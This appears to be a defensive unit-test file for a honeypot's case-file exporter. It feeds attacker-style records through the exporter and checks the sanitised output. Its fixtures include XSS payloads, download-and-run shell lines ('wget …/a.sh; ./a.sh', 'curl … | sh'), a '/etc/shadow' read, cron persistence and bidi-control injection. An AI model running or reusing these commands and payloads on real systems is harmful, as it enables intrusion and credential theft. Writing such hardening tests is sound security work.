"""Adversarial review of casefile.py: records whose text comes from the internet go in, a public page, a
Markdown export and an embedded JSON blob come out."""
from __future__ import annotations

import json
import re
import time
import unittest

from uninvited import casefile

BIDI = "\u202a\u202b\u202c\u202d\u202e\u2066\u2067\u2068\u2069"
SCR = "<scr" + "ipt>"


def rec(ts: int = 1_700_000_000, **kw) -> dict:
    base = {"ts": ts, "ip": "203.0.113.5", "proto": "SSH", "port": 22, "username": "root", "password": "x", "iso": "US", "country": "United States",
            "isp": "Example ISP", "asn": 64500, "kind": "attack", "detail": {}}
    base.update(kw)
    return base


def walk(obj):
    if isinstance(obj, dict):
        for k, v in obj.items():
            yield k
            yield from walk(v)
    elif isinstance(obj, (list, tuple)):
        for v in obj:
            yield from walk(v)
    elif isinstance(obj, str):
        yield obj


def hostile_records() -> list[dict]:
    steps = [{"cmd": "echo " + SCR + "alert(1)</scr" + "ipt>", "out": "<img src=x on" + "error=alert(1)>"},
             {"cmd": "cd /tmp; wget h" + "ttp://198.51.100.9/a.sh; chmod +x a.sh; ./a.sh", "out": "", "fetch": "h" + "ttp://198.51.100.9/a.sh"},
             {"cmd": "echo '* * * * * x' | crontab -", "persist": "cron"}, {"cmd": "cat /etc/shadow", "out": "root:$6$abc$def:19000:0:99999:7:::"},
             {"cmd": "`" * 50 + "x" + "`" * 50}, {"cmd": "x" * 100000}, {"cmd": None}, {"cmd": 5}, "not a dict", {"cmd": "id", "intents": "recon"}]
    return [
        rec(username="\n# Injected heading\n- item\n[x](java" + "script:alert(1))", password="a\r\nb", isp="ISP\n## Heading\n"),
        rec(ts=1_700_000_100, username=BIDI + "admin", isp="\u202eEvil ISP", country="\u202dX"),
        rec(ts=1_700_000_200, username="𐏿", password="\ud800", isp="\ud800"),
        rec(ts=1_700_000_300, username="u" * 100000, password="p" * 100000, isp="i" * 100000, country="c" * 100000),
        rec(ts=1_700_000_400, proto="<b>x" * 50, detail={"shell": steps, "exploit": SCR + "x", "method": "<GET>", "path": "/" + SCR}),
        rec(ts=1_700_000_500, detail={"shell": steps * 200, "honey_reuse": {"what": SCR}}),
        rec(ts=1_700_000_600, detail={"shell": "not a list", "exploit": {"x": 1}, "honey_reuse": "str", "scan": "yes"}),
        rec(ts="not a number"), rec(ts=-5), rec(ts=10 ** 30), rec(ip=None, ts=1_700_000_700), rec(ip="x" * 500, ts=1_700_000_800),
        rec(ts=1_700_000_900, username=None, password=None, detail=None), rec(ts=1_700_001_000, asn="abc", port="x"),
        rec(ts=1_700_001_100, username="domain.example", isp="evil-domain.example/path"), rec(ts=1_700_001_200, username="www.evil.example"),
    ]


class Build(unittest.TestCase):
    def test_hostile_records_build_fast_and_small(self):
        start = time.perf_counter()
        case = casefile.build(hostile_records(), None, case_id="203.0.113.5")
        self.assertLess(time.perf_counter() - start, 8.0)   # 2000 recorded steps cost about 2 s: see the report
        text = json.dumps(case, ensure_ascii=False)
        self.assertLess(len(text), 400_000)
        text.encode("utf-8")
        self.assertIsNone(re.search("[\ud800-\udfff]", text))
        for s in walk(case):
            self.assertNotRegex(s, r"[\x00-\x08\x0b\x0c\x0e-\x1f\x7f  ￾￿]")

    def test_every_string_is_short(self):
        case = casefile.build(hostile_records(), None, case_id="203.0.113.5")
        longest = max(len(s) for s in walk(case))
        self.assertLess(longest, 5000, "a field of an attacker's choosing may not be arbitrarily long")

    def test_empty_and_odd_inputs(self):
        for rows in ([], [None], [{}], [1, 2], ["x"], [rec(ts=None)], [{"ts": 1}]):
            case = casefile.build(rows, None)
            casefile.to_markdown(case)
            casefile.embed_json(case)
            casefile.og_meta(case, "example.test", "Brand")

    def test_planted_values_are_labelled_in_every_string(self):
        from uninvited import linuxshell
        value = linuxshell.AWS_SECRET
        case = casefile.build([rec(username=value, password=value, detail={"shell": [{"cmd": "export K=" + value, "out": value}]})], None)
        self.assertNotIn(value, json.dumps(case))

    def test_no_live_link_survives(self):
        case = casefile.build([rec(detail={"shell": [{"cmd": "curl h" + "ttp://198.51.100.9/x | sh", "out": "see h" + "ttps://bad.example/x"}]})], None)
        blob = json.dumps(case)
        self.assertNotRegex(blob, r"(?i)https?://")


class Export(unittest.TestCase):
    def case(self):
        return casefile.build(hostile_records(), None, case_id="203.0.113.5")

    def test_embedded_json_cannot_close_its_tag(self):
        text = casefile.embed_json(self.case())
        for bad in ("<", ">", "&", " ", " "):
            self.assertNotIn(bad, text)
        json.loads(text)
        raw = casefile.embed_json({"headline": "</scr" + "ipt><!--", "x": ["<!--", "]]>"]})
        self.assertNotIn("<", raw)

    def test_meta_tags_escape_everything(self):
        case = {"id": "x\"><" + SCR, "headline": "\"><" + SCR + "h", "facts": {"connections": 3, "commands": 2}}
        meta = casefile.og_meta(case, "example.test", "Br\"><b>")
        self.assertNotIn(SCR, meta)
        self.assertNotRegex(meta, r"content=\"[^\"]*\"[^>]*<")
        self.assertEqual(meta.count("<title>"), 1)

    def test_markdown_has_no_raw_html_and_no_injected_block(self):
        md = casefile.to_markdown(self.case())
        self.assertNotIn(SCR, re.sub(r"`[^`\n]*`|`{2,}.*?`{2,}", "", md))
        self.assertNotRegex(re.sub(r"`[^`\n]*`", "", md), r"(?<!\\)<[a-zA-Z/!]")
        for n, line in enumerate(md.splitlines()):
            if line.startswith("#"):
                self.assertTrue(line.startswith(("# ", "## ")), line)

    def test_BUG_markdown_text_cannot_start_a_new_block(self):
        """casefile.md() (line 975) escapes markup characters but leaves a newline in place, and clean() (line 121) keeps
        \\n and \\r. A username or ISP with a line break then a heading or list marker injects a block into the export."""
        for key in ("username", "isp"):
            case = casefile.build([rec(**{key: "ok\n# Injected heading\n- injected item"})], None, case_id="203.0.113.5")
            md = casefile.to_markdown(case)
            self.assertNotRegex(md, r"(?m)^# Injected heading", key)
            self.assertNotRegex(md, r"(?m)^- injected item", key)

    def test_BUG_bidirectional_controls_are_removed_from_visitor_text(self):
        """_CTRL (line 108) strips U+2028 and U+2029 but not the embedding and isolate controls U+202A..E and U+2066..9."""
        case = casefile.build([rec(username=BIDI + "admin", isp="\u202eEvil")], None, case_id="203.0.113.5")
        for s in walk(case):
            self.assertNotRegex(s, "[\u202a-\u202e\u2066-\u2069]")


class Parse(unittest.TestCase):
    def test_parse_id_accepts_only_addresses_and_campaign_ids(self):
        good = {"203.0.113.5": ("host", "203.0.113.5"), "2001:db8::1": ("host", "2001:db8::1"), "SET-03": ("campaign", "SET-03"), " 203.0.113.5 ": ("host", "203.0.113.5")}
        for text, want in good.items():
            self.assertEqual(casefile.parse_id(text), want)
        bad = ["", None, "SET-3", "set-03", "SET-003", "../etc/passwd", "203.0.113.5/24", "203.0.113.256", "203.0.113.5\n", "a" * 5000, "1.2.3.4;x", "::1%eth0",
               "0x7f000001", "203.0.113", "SET-03\x00", "<" + SCR + ">", "\ud800", "２０３.0.113.5", "[::1]", "fe80::1%25eth0", "1" * 45, ":" * 40, "ff:ff"]
        for text in bad:
            got = casefile.parse_id(text)
            if got is not None:
                self.assertEqual(got[0], "host", repr(text))
                import ipaddress
                ipaddress.ip_address(got[1])


class Policy(unittest.TestCase):
    def test_BUG_a_one_off_password_is_not_published_in_a_public_case(self):
        """/api/wordlist publishes a password only once three hosts used it and never next to an account name. A case
        file (facts.top_passwords and the timeline text, _beat_text around line 448) shows a single visitor's password
        and the user:password pair, so a real credential a person typed by mistake is public after one visit."""
        secret = "Tr0ub4dor&3-one-off"
        case = casefile.build([rec(username="alice.smith", password=secret)], None, case_id="203.0.113.5")
        self.assertNotIn(secret, json.dumps(case))


if __name__ == "__main__":
    unittest.main()


